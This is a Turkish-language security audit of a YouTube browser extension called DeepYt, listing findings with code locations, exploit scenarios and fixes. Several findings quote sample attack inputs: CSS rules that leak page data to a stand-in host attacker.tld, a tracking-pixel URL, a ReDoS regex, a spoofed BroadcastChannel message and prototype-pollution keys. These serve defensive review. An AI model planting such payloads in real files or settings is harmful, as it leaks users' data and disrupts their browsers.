### GÜVENLİK DENETİMİ: DeepYt Kod Tabanı ve Son Değişiklikler

**Risk Değerlendirmesi:** Yüksek

#### **Bulgular:**

**[Özel CSS Enjeksiyonu ile Veri Sızdırma ve Dış Kaynak Yükleme (CSS Injection)]** (Önem: Yüksek)
- **Konum:** `src/content/modules/player-ux.js:622-637`, `src/popup/popup.js:1102-1126`, `src/shared/storage.js:180-182`
- **İstismar Senaryosu (The Exploit):** `custom_css` değeri hiçbir doğrulama/filtreleme olmadan doğrudan `<style id="dyt-custom-css">` içine basılmaktadır. Kötü amaçlı hazırlanmış bir JSON ayar yedeği (`importSettings` / `importFullBackup`) kullanıcı tarafından içe aktarıldığında, `@import url("https://attacker.tld/...")` veya `input[value^="..."] { background: url("https://attacker.tld/leak?...") }` benzeri CSS kuralları YouTube oturumunda dış sunuculara ağ isteği göndererek eklentinin "sıfır harici istek" garantisini kırabilir ve sayfa içi öznitelik verilerini sızdırabilir.
- **Çözüm (The Fix):** `custom_css` içine `@import`, `url(`, `expression(`, `behavior:`, `-moz-binding` içeren kuralları reddeden veya temizleyen bir doğrulayıcı ekle; JSON Import sırasında `custom_css_enabled` alanını varsayılan olarak `false` bırakıp kullanıcıdan açık onay iste.

**[Klasör Özel İkonunda SVG Data URL Enjeksiyonu (`data:image/svg+xml`)]** (Önem: Yüksek)
- **Konum:** `src/shared/storage.js:94-97`, `src/popup/popup.js:640, 762`
- **İstismar Senaryosu (The Exploit):** `normalizeFolder` fonksiyonu `data:image/svg+xml;base64,` biçimini kabul etmektedir. `<img src="data:image/svg+xml;base64,...">` içinde betikler doğrudan çalışmasa da kötü amaçlı bir SVG dosyası `<foreignObject>`, harici referans denemeleri veya aşırı karmaşık vektör filtreleri (SVG DoS / Billion Laughs) içerebilir ve kullanıcı resmi yeni sekmede açtığında betik çalıştırma riski doğurur. Ayrıca base64 uzunluk sınırı olmadığı için dev veri yükleriyle `storage.local` kotası doldurulabilir.
- **Çözüm (The Fix):** `storage.js` içinde `svg+xml` kabulünü kaldır (yalnızca raster `png|jpeg|jpg|webp|gif` izin ver; popup zaten `canvas` üzerinden WebP/PNG rasterize ediyor) ve `customIcon` için maksimum karakter uzunluğu (ör. `<= 65536` karakter) zorunlu kıl.

**[0ms Senkron Filtre Hattında Regex Hizmet Reddi (ReDoS)]** (Önem: Yüksek)
- **Konum:** `src/content/modules/filters.js:75-85, 255-257, 282-326`
- **İstismar Senaryosu (The Exploit):** Paylaşılan bir JSON yedeği aracılığıyla `blocked_keywords` listesine `/(a+)+$/i` gibi üstel geri izlemeli bir Regex eklendiğinde, `observer.js` içindeki 0ms senkron `filterNode` kancası her yeni YouTube kartında bunu çalıştırarak tarayıcı sekmesini tamamen kilitleyebilir (DoS).
- **Çözüm (The Fix):** Regex uzunluğunu sınırla (ör. `<= 200` karakter), iç içe nicelendirici desenlerini reddet, toplam kural sayısını sınırla (ör. `<= 500`) veya karmaşık regex'leri reddedip düz metne düşür.

**[JSON Yedekleme Sırasında `lock_password_hash` Açığa Çıkması ve Salt'sız SHA-256]** (Önem: Orta)
- **Konum:** `src/shared/storage.js:203-209, 250-264, 320-335`, `src/popup/popup.js:1253, 1479`
- **İstismar Senaryosu (The Exploit):** (1) `exportSettings` ve `exportFullBackup` fonksiyonları `DEFAULT_SETTINGS` içindeki tüm anahtarları dışa aktarır — buna `lock_password_hash` de dahildir. Kullanıcı ayarlarını paylaştığında yerel kilit şifresinin özeti de dosyayla birlikte dışa çıkar. (2) `sha256(text)` sabit/salt'sız tek tur SHA-256 kullandığından kısa yerel şifreler gökkuşağı tablosu veya GPU kaba kuvvetiyle saniyeler içinde kırılabilir.
- **Çözüm (The Fix):** `exportSettings` ve `exportFullBackup` çıktısından `lock_password_hash` (ve `watch_time_*` gibi cihaza özel gizli anahtarları) hariç tut; şifre özetlemesini Web Crypto `PBKDF2` (rastgele 16 byte salt + >=100.000 iterasyon) ile yükselt.

**[JSON İçe Aktarımda Boyut Sınırı Eksikliği ve Güvensiz Deserileştirme Riski]** (Önem: Orta)
- **Konum:** `src/shared/storage.js:158-201`, `src/popup/popup.js:1204-1219`
- **İstismar Senaryosu (The Exploit):** `elFileInput` seçilen JSON dosyasının boyutunu denetlemeden `file.text()` ve `JSON.parse()` çağırır; yüzlerce MB'lık bir dosya popup sürecini çökertebilir. Ayrıca `sanitizeSettingsPatch` içinde `defaultVal === null` (`custom_profile_snapshot`) veya dizi alanlarında (`blocked_keywords`, `blocked_channels`, `schedule_days`) iç öğe tip/boyut doğrulaması ve `__proto__`/`constructor`/`prototype` anahtar filtresi bulunmamaktadır.
- **Çözüm (The Fix):** Dosya okuma öncesi `file.size <= 5 * 1024 * 1024` (5 MB) sınırı koy; `JSON.parse` reviver ile `__proto__`, `constructor`, `prototype` anahtarlarını reddet; dizi alanlarının öğe tiplerini (`typeof x === 'string'` vb.) ve uzunluklarını doğrula.

**[`BroadcastChannel('deepyt-playback')` Yetkisiz Mesaj Tetikleme]** (Önem: Orta)
- **Konum:** `src/content/modules/player-ux.js:18-25, 215-225`
- **İstismar Senaryosu (The Exploit):** `BroadcastChannel` aynı origin (`https://www.youtube.com`) içindeki tüm bağlamlar arasında paylaşılır. Sayfa bağlamındaki bir betik veya aynı origin'de çalışan başka bir eklenti, `'deepyt-playback'` kanalına `{ type: 'playing', tabId: 'spoof' }` göndererek kullanıcının aktif videosunu uzaktan duraklatabilir.
- **Çözüm (The Fix):** Tek sekme oynatma eşgüdümünü sayfa origin'ine açık `BroadcastChannel` yerine yalnızca eklenti bağlamına izole `extApi.runtime.sendMessage` / `service-worker.js` üzerinden yürüt.

**[Kilit Ekranı (`lock_mode`) ve Zamanlama (`schedule_lock_power`) İstemci Tarafı Bypass Riski]** (Önem: Düşük)
- **Konum:** `src/popup/popup.js:1419-1488, 1518-1524`, `src/content/modules/productivity.js:152-156`
- **İstismar Senaryosu (The Exploit):** Kilit ekranı yalnızca popup DOM'unda `hidden` özniteliği ve `unlocked` yerel değişkeni ile uygulanır. Ayrıca `schedule_lock_power` kontrolü `popup.js` içinde `state.schedule_enabled && state.schedule_lock_power` koşuluna bakar; aktif zaman penceresi içinde olup olmadığını kontrol etmediğinden zamanlama penceresi dışında bile güç butonunu kilitleyebilir, öte yandan kullanıcı DevTools veya `storage.local` üzerinden kilidi kolayca aşabilir.
- **Çözüm (The Fix):** Popup güç butonu kilidini gerçek zaman penceresi (`isWithinSchedule`) ile hizala; kilit özelliğinin "öz-disiplin / sürtünme aracı" olduğunu (kriptografik erişim kontrolü olmadığını) arayüzde açıkça belirt.

**[Kanal Avatar URL Protokol Doğrulaması Eksikliği]** (Önem: Düşük)
- **Konum:** `src/shared/storage.js:37, 43`, `src/content/modules/folders.js:334-340`
- **İstismar Senaryosu (The Exploit):** İçe aktarılan bir klasör yedeğindeki `ch.avatar` alanı herhangi bir string kabul eder ve doğrudan `<img src="...">` olarak YouTube sayfasına basılır. Kötü amaçlı bir yedek dosyası `https://attacker.tld/track.png` gibi bir izleme pikseli ekleyerek kullanıcının IP'sini ve YouTube kullanım saatlerini dış sunucuya bildirebilir.
- **Çözüm (The Fix):** `normalizeChannel` içinde `avatar` alanını yalnızca güvenilir YouTube CDN alan adlarıyla (`^https:\/\/(yt\d+|lh\d+)\.ggpht\.com\/` veya `^https:\/\/yt\d+\.googleusercontent\.com\/`) sınırla; diğer tüm URL'leri boş string'e çevir.

#### **Gözlemler:**
- **XSS ve CSP Uyumluluğu (Güçlü Yön):** Aktif kod tabanında (`src/**`) `innerHTML`, `outerHTML`, `document.write`, `eval`, `new Function` veya inline olay işleyicisi bulunmamaktadır; tüm dinamik DOM düğümleri `createElement` + `textContent` ile üretilmektedir.
- **Hardcoded Secret / Telemetri (Temiz):** Kod tabanında gömülü API anahtarı, token, şifre veya harici analitik/telemetri uç noktası tespit edilmemiştir.
- **Komut Enjeksiyonu (`test-zen.bat` & `package.json`):** `test-zen.bat` yerel geliştirme betiğidir ve üretim paketine dahil edilmemektedir (`--ignore-files`). `ZEN_EXE` değişkeni çift tırnak içinde kullanılmıştır (`--firefox="%ZEN_EXE%"`), ancak `where zen.exe` çıktısının beklenmedik karakter içermesi ihtimaline karşı yalnızca güvenilir yerel ortamda çalıştırılmalıdır.
- **`manifest.json` İzin Kapsamı & AMO İncelemesi:** `all_frames: true` (`manifest.json:66`) YouTube içindeki gömülü alt çerçevelerde de tüm content script'lerin çalışmasına neden olur; gerekmiyorsa `all_frames: false` yapılması saldırı yüzeyini ve bellek kullanımını daraltır. `tabs` izni yalnızca popup'taki "Sekmeyi Yenile" butonu (`tabs.query` + `tabs.reload`) için kullanılmaktadır; AMO incelemesinde en az ayrıcalık (least privilege) ilkesi gereği `activeTab` ile değiştirilmesi değerlendirilebilir.
- **Debug Günlüğü (`debug_logging`):** Varsayılan `false` olarak ayarlıdır; etkinleştirildiğinde yalnızca hata nesneleri ve genel bilgi mesajları yazar, hassas kullanıcı verisi veya şifre özeti loglamaz.
